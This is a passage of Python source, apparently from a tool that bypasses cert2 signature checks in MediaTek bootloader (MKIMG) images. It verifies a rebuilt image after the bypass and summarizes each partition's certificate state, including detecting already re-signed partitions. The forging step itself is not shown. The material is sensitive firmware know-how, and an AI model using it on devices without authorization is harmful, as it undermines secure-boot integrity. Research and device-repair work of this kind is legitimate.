    if rebuilt is not None:
        orig_names = [p.name for p in image.partitions]
        new_names = [p.name for p in rebuilt.partitions]
        if orig_names != new_names:
            verify_errors.append(
                f"partition layout changed during rebuild: {orig_names} -> {new_names}"
            )
        by_name = {p.name: p for p in rebuilt.partitions}
        for name, payload in expected_payloads.items():
            np = by_name.get(name)
            if np is None:
                verify_errors.append(f"partition {name!r} missing after rebuild")
                continue
            if bytes(np.data) != payload:
                verify_errors.append(f"partition {name!r} payload changed during cert2 bypass rebuild")
        for name in res.bypassed_partitions:
            np = by_name.get(name)
            np_orig = image.find_partition(name)
            if np is None or np.cert2 is None or np_orig is None:
                verify_errors.append(f"partition {name!r}: rebuilt cert2 missing")
                continue
            hh, ih = np.compute_hashes()
            ok, detail = verify_cert2_bypass_structure(
                genuine_cert_raw.get(name, original_cert2_data[name]),
                np.cert2.data,
                hh,
                ih,
                part_modes.get(name, effective),
            )
            if not ok:
                verify_errors.append(f"partition {name!r}: {detail}")
            entry = entry_by_partition.get(name)
            if entry is not None and ok:
                entry.structure_verified = True
        for name, old_cert2 in original_cert2_data.items():
            if name in res.bypassed_partitions:
                continue
            np = by_name.get(name)
            if np is None or np.cert2 is None or bytes(np.cert2.data) != old_cert2:
                verify_errors.append(f"partition {name!r}: untouched cert2 was modified")

    if verify_errors:
        res.status = "error"
        res.errors.extend(verify_errors)
        res.applied = False
        for name in res.bypassed_partitions:
            entry = entry_by_partition.get(name)
            if entry is not None:
                entry.status = "failed"
                entry.structure_verified = False
        return raw, res

    res.applied = True
    res.status = "bypassed"
    res.structure_verified = True
    res.new_size = len(new_raw)
    res.size_delta = len(new_raw) - len(raw)
    res.new_sha256 = hashlib.sha256(new_raw).hexdigest()
    if res.trailing_zero_padding_trimmed:
        res.notes.append(
            f"{res.trailing_zero_padding_trimmed:,} B of cert2 bypass growth absorbed by trimming "
            f"trailing zero padding; image size stays {len(new_raw):,} B"
        )
    res.notes.append(
        f"cert2 {effective} bypass applied to: {', '.join(res.bypassed_partitions)} "
        f"({len(raw):,} B -> {len(new_raw):,} B, delta {res.size_delta:+,} B)"
    )
    return new_raw, res


def summarize_certificates(raw: bytes) -> str:
    try:
        raw = bytes(raw)
        if not _looks_like_mtk_container(raw):
            return "no MediaTek MKIMG container (no cert2 certificates)"
        image = MtklkImage.parse(raw)
    except Exception as exc:
        return f"certificate inspection failed: {exc}"
    parts: List[str] = []
    for part in image.partitions:
        if part.cert2 is None:
            parts.append(f"{part.name}: no cert2")
            continue
        status = part.cert2_status()
        if status is True:
            state = "cert2 matches"
        elif status is False:
            state = "cert2 MISMATCH"
        elif extract_existing_cert2(part.cert2.data) is not None:
            state = "cert2 already re-signed (bypass present)"
        else:
            state = "cert2 unparseable"
        parts.append(f"{part.name}: {state} ({len(part.cert2.data)} B)")
    return "; ".join(parts) if parts else "no partitions found"
